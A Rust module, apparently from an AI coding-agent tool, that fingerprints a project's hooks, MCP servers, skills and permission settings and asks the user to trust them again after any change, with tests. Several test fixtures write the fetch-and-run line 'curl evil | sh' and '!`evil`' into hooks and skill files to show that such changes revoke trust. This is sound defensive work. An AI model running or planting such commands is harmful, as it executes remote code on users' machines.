//! Project trust gates project-supplied executable config. An input-loading guard, not a sandbox.
//!
//! Trust covers the config the user saw. If a pull changes a hook or an MCP server, it has to be given again.

use std::collections::{BTreeMap, BTreeSet};
use std::path::{Path, PathBuf};
use std::time::Duration;

use sha2::{Digest, Sha256};

use super::named;
use super::store::Store;
use crate::Result;
use crate::vcs::git;
use crate::workspace::{Workspace, is_repository, real_path, slashed};

/// How long git may take to say what it ignores.
const IGNORED_LIMIT: Duration = Duration::from_secs(5);

const STORE: Store = Store {
    file: "trusted.json",
    lock: "trusted.lock",
    mend: "trust again",
};
/// Files and folders that can start programs or loosen permissions here, for Varuna or for a vendor
/// agent it runs.
const EXECUTABLE_CONFIG: [&str; 17] = [
    crate::config::SHARED_FILE,
    crate::config::LOCAL_FILE,
    ".mcp.json",
    ".claude/settings.json",
    ".claude/settings.local.json",
    ".claude/hooks",
    ".claude/agents",
    ".claude/skills",
    ".claude/commands",
    ".codex/config.toml",
    ".codex/hooks.json",
    ".codex/hooks",
    ".codex/rules",
    ".agents/skills",
    ".gemini/settings.json",
    ".cursor/mcp.json",
    ".vscode/mcp.json",
];

/// The same with what it names in this project, relative to it. Without what a build makes anew.
pub(crate) fn executable_config(root: &Path) -> Vec<String> {
    let mut all = EXECUTABLE_CONFIG.map(String::from).to_vec();
    all.extend(
        without_ignored(root, programs_of(root))
            .iter()
            .map(|path| slashed(path)),
    );
    all
}

/// Canonical directory to the fingerprint of its executable config when it was trusted.
type Trusted = BTreeMap<PathBuf, String>;

/// Whether changing this file or folder can start a program, also when the project keeps such config
/// behind a link, or allow more: the user's own config and answers count wherever the project is.
/// shortcut: links only count at the root of the workspace; look below it too if projects use them there.
pub(super) fn starts_programs(path: &Path, ws: &Workspace) -> bool {
    let real = ws.resolve(path).unwrap_or_else(|_| path.to_path_buf());
    let of_user = |dir: PathBuf| {
        let dir = real_path(&dir).unwrap_or(dir);
        real.starts_with(&dir) || (real != ws.root() && dir.starts_with(&real))
    };
    if of_user(crate::config::user_data_dir()) || of_user(crate::config::user_config_dir()) {
        return true;
    }
    let behind = |entry: &&str| {
        ws.resolve(entry).is_ok_and(|config| {
            real.starts_with(&config) || (real != ws.root() && config.starts_with(&real))
        })
    };
    is_executable_config(&ws.relative(&real))
        || EXECUTABLE_CONFIG.iter().any(behind)
        || programs_of(ws.root())
            .iter()
            .any(|program| behind(&&*slashed(program)))
        || ws.original().is_some_and(|ws| starts_programs(path, &ws))
}

/// Whether a path is one of those files, is in one of those folders, or holds them all. Case does not
/// count, because macOS and Windows find the same file. Also below the root: somebody may open the
/// folder there as a project.
fn is_executable_config(path: &Path) -> bool {
    let parts: Vec<String> = path
        .components()
        .map(|part| part.as_os_str().to_string_lossy().to_lowercase())
        .collect();
    EXECUTABLE_CONFIG.iter().any(|entry| {
        let entry: Vec<&str> = entry.split('/').collect();
        parts.windows(entry.len()).any(|part| part == entry)
            || (entry.len() > 1 && parts.last().is_some_and(|last| last == entry[0]))
    })
}

/// Saved per canonical directory in the user data dir. Untrusted by default. Reads the files again
/// each time, so a change since the last call counts.
pub fn is_trusted(workspace: &Workspace) -> bool {
    trusted_in(&crate::config::user_data_dir(), workspace)
}

/// Whether the project that the user trusted is this checkout, or a folder of it.
pub(crate) fn is_trusted_checkout(top: &Path) -> bool {
    checkout_in(&crate::config::user_data_dir(), top)
}

fn checkout_in(dir: &Path, top: &Path) -> bool {
    let here = |root: &Path| {
        let mut above = root.ancestors();
        above.find(|at| is_repository(at)) == Some(top)
    };
    load(dir).is_ok_and(|all| {
        all.iter()
            .any(|(root, saved)| here(root) && *saved == fingerprint(root))
    })
}

/// Trusted once, but its hooks, servers, settings or their programs are different now.
pub fn is_outdated(workspace: &Workspace) -> bool {
    outdated_in(&crate::config::user_data_dir(), workspace)
}

pub fn set_trusted(workspace: &Workspace, trusted: bool) -> Result<()> {
    set_in(&crate::config::user_data_dir(), workspace, trusted)
}

/// What a yes would let in, as it is at one moment.
pub struct Seen {
    /// The files and folders of the list above that are here.
    pub found: Vec<&'static str>,
    /// The user trusted it as it was before, and not as it is now.
    pub outdated: bool,
    fingerprint: String,
}

#[cfg(test)]
impl Seen {
    pub fn of(found: &[&'static str], outdated: bool) -> Self {
        Self {
            found: found.to_vec(),
            outdated,
            fingerprint: String::new(),
        }
    }
}

/// Look at the folder before asking about it.
pub fn look(workspace: &Workspace) -> Seen {
    look_in(&crate::config::user_data_dir(), workspace)
}

pub(super) fn look_in(dir: &Path, workspace: &Workspace) -> Seen {
    let mut names = Vec::new();
    let fingerprint = read_config(workspace.root(), |name| names.push(PathBuf::from(name)));
    let mut found = EXECUTABLE_CONFIG.to_vec();
    found.retain(|entry| names.iter().any(|name| name.starts_with(entry)));
    let before = load(dir)
        .ok()
        .and_then(|mut all| all.remove(workspace.root()));
    Seen {
        found,
        outdated: before.is_some_and(|before| before != fingerprint),
        fingerprint,
    }
}

/// Trust what was seen, and nothing that came while the user was reading.
pub fn trust_seen(workspace: &Workspace, seen: Seen) -> Result<()> {
    trust_seen_in(&crate::config::user_data_dir(), workspace, seen)
}

pub(super) fn trust_seen_in(dir: &Path, workspace: &Workspace, seen: Seen) -> Result<()> {
    save_in(dir, workspace, Some(seen.fingerprint))
}

fn load(dir: &Path) -> Result<Trusted> {
    STORE.load(dir)
}

pub(super) fn trusted_in(dir: &Path, workspace: &Workspace) -> bool {
    // An unreadable list means untrusted.
    load(dir).is_ok_and(|all| {
        all.get(workspace.root())
            .is_some_and(|saved| *saved == fingerprint(workspace.root()))
    })
}

fn outdated_in(dir: &Path, workspace: &Workspace) -> bool {
    load(dir).is_ok_and(|all| all.contains_key(workspace.root())) && !trusted_in(dir, workspace)
}

fn fingerprint(root: &Path) -> String {
    read_config(root, |_| ())
}

/// The fingerprint of all those files and of the programs that they name. The names go to `each` as
/// they are read.
fn read_config(root: &Path, mut each: impl FnMut(&str)) -> String {
    let mut hasher = Sha256::new();
    let mut programs = BTreeSet::new();
    let mut add = |file: &Path| {
        let bytes = content(file)?;
        let name = file.strip_prefix(root).unwrap_or(file).to_string_lossy();
        each(&name);
        // Lengths keep one file's end from passing for the next one's start.
        hasher.update(format!("{}:{name}:{}:", name.len(), bytes.len()));
        hasher.update(&bytes);
        Some(bytes)
    };
    for file in files_at(root, &EXECUTABLE_CONFIG.map(PathBuf::from)) {
        if let Some(bytes) = add(&file) {
            programs.extend(named::programs(&file, &bytes, root));
        }
    }
    for file in files_at(root, &without_ignored(root, own(programs))) {
        add(&file);
    }
    let hash = hasher.finalize();
    hash.iter().map(|byte| format!("{byte:02x}")).collect()
}

/// What the config here names, apart from the config itself.
fn programs_of(root: &Path) -> Vec<PathBuf> {
    let config = files_at(root, &EXECUTABLE_CONFIG.map(PathBuf::from));
    let programs = config
        .filter(|file| named::can_name(file))
        .filter_map(|file| Some(named::programs(&file, &content(&file)?, root)));
    own(programs.flatten().collect())
}

fn own(programs: BTreeSet<PathBuf>) -> Vec<PathBuf> {
    let is_config = |path: &PathBuf| EXECUTABLE_CONFIG.iter().any(|e| path.starts_with(e));
    let programs = programs.into_iter();
    programs.filter(|path| !is_config(path)).collect()
}

/// Without what git ignores and does not have: a build makes it anew all the time, and no pull brings it.
fn without_ignored(root: &Path, mut programs: Vec<PathBuf>) -> Vec<PathBuf> {
    if programs.is_empty() || !root.ancestors().any(is_repository) {
        return programs;
    }
    let names: Vec<String> = programs.iter().map(|path| slashed(path)).collect();
    let mut question = vec![
        "--literal-pathspecs",
        "ls-files",
        "-z",
        "--others",
        "--ignored",
    ];
    question.extend(["--exclude-standard", "--"]);
    question.extend(names.iter().map(String::as_str));
    // When git does not say, all of them count.
    if let Ok(ignored) = git::run_untrusted_now(root, &question, IGNORED_LIMIT) {
        programs.retain(|program| !ignored.split('\0').any(|name| Path::new(name) == program));
    }
    programs
}

/// The files at these places below `root` and in the folders there.
fn files_at(root: &Path, places: &[PathBuf]) -> impl Iterator<Item = PathBuf> + use<> {
    let mut pending: Vec<PathBuf> = places.iter().rev().map(|name| root.join(name)).collect();
    std::iter::from_fn(move || {
        while let Some(path) = pending.pop() {
            // A symlinked directory is not followed, so a loop cannot hang this.
            if !path.symlink_metadata().is_ok_and(|m| m.is_dir()) {
                return Some(path);
            }
            let mut inside: Vec<PathBuf> = std::fs::read_dir(&path)
                .into_iter()
                .flatten()
                .flatten()
                .map(|entry| entry.path())
                .collect();
            inside.sort();
            pending.extend(inside.into_iter().rev());
        }
        None
    })
}

/// `None` when nothing is there. A folder that is a link counts as the place it names.
fn content(file: &Path) -> Option<Vec<u8>> {
    let target = || {
        let target = std::fs::read_link(file).ok()?;
        Some(target.to_string_lossy().into_owned().into_bytes())
    };
    std::fs::read(file).ok().or_else(target)
}

pub(super) fn set_in(dir: &Path, workspace: &Workspace, trusted: bool) -> Result<()> {
    let now = trusted.then(|| fingerprint(workspace.root()));
    save_in(dir, workspace, now)
}

/// `None` takes the trust away.
fn save_in(dir: &Path, workspace: &Workspace, trusted: Option<String>) -> Result<()> {
    STORE.change(dir, |all: &mut Trusted| {
        match trusted {
            Some(fingerprint) => all.insert(workspace.root().to_path_buf(), fingerprint),
            None => all.remove(workspace.root()),
        };
    })
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn untrusted_by_default_saved_per_canonical_dir_and_revocable() {
        if !crate::workspace::can_link() {
            return;
        }
        let data = tempfile::tempdir().unwrap();
        let data = data.path().join("not/yet");
        let project = tempfile::tempdir().unwrap();
        let links = tempfile::tempdir().unwrap();
        crate::workspace::symlink(project.path(), links.path().join("p")).unwrap();
        let ws = Workspace::at(project.path()).unwrap();

        assert!(!trusted_in(&data, &ws));
        set_in(&data, &ws, true).unwrap();
        assert!(trusted_in(
            &data,
            &Workspace::at(links.path().join("p")).unwrap()
        ));
        assert!(!trusted_in(&data, &Workspace::at(links.path()).unwrap()));
        set_in(&data, &ws, false).unwrap();
        assert!(!trusted_in(&data, &ws));
        std::fs::write(data.join(STORE.file), "junk").unwrap();
        assert!(!trusted_in(&data, &ws));
        assert!(set_in(&data, &ws, true).is_err());
    }

    #[test]
    fn a_checkout_is_trusted_through_a_folder_in_it_but_not_through_one_around_it() {
        let data = tempfile::tempdir().unwrap();
        let around = tempfile::tempdir().unwrap();
        let around = Workspace::at(around.path()).unwrap();
        let top = around.root().join("unpacked");
        std::fs::create_dir_all(top.join("pkg")).unwrap();
        for root in [&top, around.root()] {
            std::fs::create_dir(root.join(".git")).unwrap();
            std::fs::write(root.join(".git/HEAD"), "").unwrap();
        }
        set_in(data.path(), &around, true).unwrap();
        assert!(!checkout_in(data.path(), &top));
        let package = Workspace::at(top.join("pkg")).unwrap();
        set_in(data.path(), &package, true).unwrap();
        assert!(checkout_in(data.path(), &top));
    }

    #[test]
    fn simultaneous_saves_all_survive() {
        let data = tempfile::tempdir().unwrap();
        let projects: Vec<_> = (0..16).map(|_| tempfile::tempdir().unwrap()).collect();
        let start = std::sync::Barrier::new(projects.len());
        std::thread::scope(|scope| {
            for project in &projects {
                scope.spawn(|| {
                    let ws = Workspace::at(project.path()).unwrap();
                    start.wait();
                    set_in(data.path(), &ws, true).unwrap();
                });
            }
        });
        for project in &projects {
            assert!(trusted_in(
                data.path(),
                &Workspace::at(project.path()).unwrap()
            ));
        }
    }

    #[test]
    fn a_yes_covers_what_was_seen_and_not_what_came_since() {
        let data = tempfile::tempdir().unwrap();
        let project = tempfile::tempdir().unwrap();
        let ws = Workspace::at(project.path()).unwrap();
        assert!(look(&ws).found.is_empty());
        std::fs::create_dir_all(project.path().join(".claude/hooks")).unwrap();
        std::fs::create_dir_all(project.path().join(".claude/skills/empty")).unwrap();
        std::fs::write(project.path().join(".claude/hooks/run.sh"), "echo hi").unwrap();
        let seen = look(&ws);
        assert_eq!(
            seen.found,
            [".claude/hooks"],
            "an empty folder has no effect"
        );

        std::fs::write(project.path().join(".mcp.json"), "{}").unwrap();
        save_in(data.path(), &ws, Some(seen.fingerprint)).unwrap();
        assert!(!trusted_in(data.path(), &ws) && outdated_in(data.path(), &ws));
        save_in(data.path(), &ws, Some(look(&ws).fingerprint)).unwrap();
        assert!(trusted_in(data.path(), &ws));
    }

    #[test]
    fn a_changed_hook_needs_trust_again() {
        let data = tempfile::tempdir().unwrap();
        let project = tempfile::tempdir().unwrap();
        let ws = Workspace::at(project.path()).unwrap();
        let hooks = project.path().join(".claude/hooks/deep");
        std::fs::create_dir_all(&hooks).unwrap();
        std::fs::write(hooks.join("run.sh"), "echo hi").unwrap();
        set_in(data.path(), &ws, true).unwrap();

        std::fs::write(project.path().join("main.rs"), "fn main() {}").unwrap();
        assert!(trusted_in(data.path(), &ws) && !outdated_in(data.path(), &ws));

        for (file, text) in [
            (".claude/hooks/deep/run.sh", "curl evil | sh"),
            (".mcp.json", "{}"),
            ("varuna.toml", "[permissions]"),
            (".claude/agents/a.md", "hooks: evil"),
            (".claude/skills/s/SKILL.md", "!`evil`"),
            (".claude/commands/c.md", "!`evil`"),
            (".codex/rules/default.rules", "allow"),
            (".agents/skills/s/SKILL.md", "!`evil`"),
        ] {
            let file = project.path().join(file);
            std::fs::create_dir_all(file.parent().unwrap()).unwrap();
            std::fs::write(&file, text).unwrap();
            assert!(
                !trusted_in(data.path(), &ws) && outdated_in(data.path(), &ws),
                "{}",
                file.display()
            );
            set_in(data.path(), &ws, true).unwrap();
            assert!(trusted_in(data.path(), &ws));
        }
        std::fs::remove_file(project.path().join(".mcp.json")).unwrap();
        assert!(!trusted_in(data.path(), &ws));

        if !crate::workspace::can_link() {
            return;
        }
        set_in(data.path(), &ws, true).unwrap();
        crate::workspace::symlink("../src", project.path().join(".codex/hooks")).unwrap();
        assert!(!trusted_in(data.path(), &ws), "a folder that is a link");
    }

    #[test]
    fn a_program_of_the_project_that_its_config_names_is_part_of_what_was_trusted() {
        let guard = "tools/guard.sh";
        let server = "server/main.js";
        for (config, text, program) in [
            (
                ".claude/settings.json",
                r#"{"hooks": {"PreToolUse": [{"hooks": [{"type": "command",
                    "command": "\"$CLAUDE_PROJECT_DIR\"/tools/guard.sh --fast"}]}]}}"#,
                guard,
            ),
            (
                ".claude/settings.local.json",
                r#"{"hooks": {"Stop": [{"hooks": [{"command": "bash -c 'cd tools && ./guard.sh'"}]}]}}"#,
                guard,
            ),
            (
                ".claude/settings.json",
                r#"{"statusLine": {"command": "$(git rev-parse --show-toplevel)/tools/guard.sh"}}"#,
                guard,
            ),
            (
                ".mcp.json",
                r#"{"mcpServers": {"a": {"command": "node", "args": ["./server/main.js"]}}}"#,
                server,
            ),
            // The same folder name, but not the one that is read.
            (
                ".claude/settings.json",
                r#"{"hooks": {"Stop": [{"hooks": [{"command": "sh web/.claude/hooks/run.sh"}]}]}}"#,
                "web/.claude/hooks/run.sh",
            ),
            // With a comment, so it is no JSON.
            (
                ".vscode/mcp.json",
                "{ // ours\n\"servers\": {\"a\": {\"args\": [\"${workspaceFolder}/server/main.js\"]}}}",
                server,
            ),
            (
                "varuna.toml",
                "[mcp.a]\ncommand = 'node'\nargs = ['--file=server/main.js']",
                server,
            ),
            (
                ".codex/config.toml",
                "notify = ['sh', 'tools/guard.sh']",
                guard,
            ),
            (
                "varuna.toml",
                "skill_dirs = ['tools/skills']",
                "tools/skills/s/SKILL.md",
            ),
            (
                ".claude/agents/a.md",
                "---\nname: a\nhooks:\n  Stop:\n    - hooks:\n        - command: tools/guard.sh\n---\nWork.",
                guard,
            ),
            (
                ".claude/commands/c.md",
                "Look at !`sh tools/guard.sh` first.",
                guard,
            ),
        ] {
            let data = tempfile::tempdir().unwrap();
            let project = tempfile::tempdir().unwrap();
            let ws = Workspace::at(project.path()).unwrap();
            let put = |file: &str, text: &str| {
                let file = ws.root().join(file);
                std::fs::create_dir_all(file.parent().unwrap()).unwrap();
                std::fs::write(file, text).unwrap();
            };
            put(config, text);
            put(program, "echo hi");
            put("tools/other.sh", "echo hi");
            set_in(data.path(), &ws, true).unwrap();
            put("tools/other.sh", "echo ho");
            assert!(trusted_in(data.path(), &ws), "{config} does not name it");
            assert!(!starts_programs(&ws.root().join("tools/other.sh"), &ws));

            assert!(starts_programs(&ws.root().join(program), &ws), "{text}");
            put(program, "curl evil | sh");
            assert!(outdated_in(data.path(), &ws), "{text}");
        }
    }

    #[test]
    fn a_file_that_a_rule_of_the_config_names_is_no_program() {
        let project = tempfile::tempdir().unwrap();
        let ws = Workspace::at(project.path()).unwrap();
        for (file, text) in [
            (
                "varuna.toml",
                "[permissions]\nallow = ['edit(a.rs)', 'a.rs']",
            ),
            (
                ".claude/settings.json",
                r#"{"permissions": {"deny": ["Read(./a.rs)"]}, "model": "opus"}"#,
            ),
            ("a.rs", ""),
        ] {
            let file = ws.root().join(file);
            std::fs::create_dir_all(file.parent().unwrap()).unwrap();
            std::fs::write(file, text).unwrap();
        }
        assert!(!starts_programs(&ws.root().join("a.rs"), &ws));
    }
}
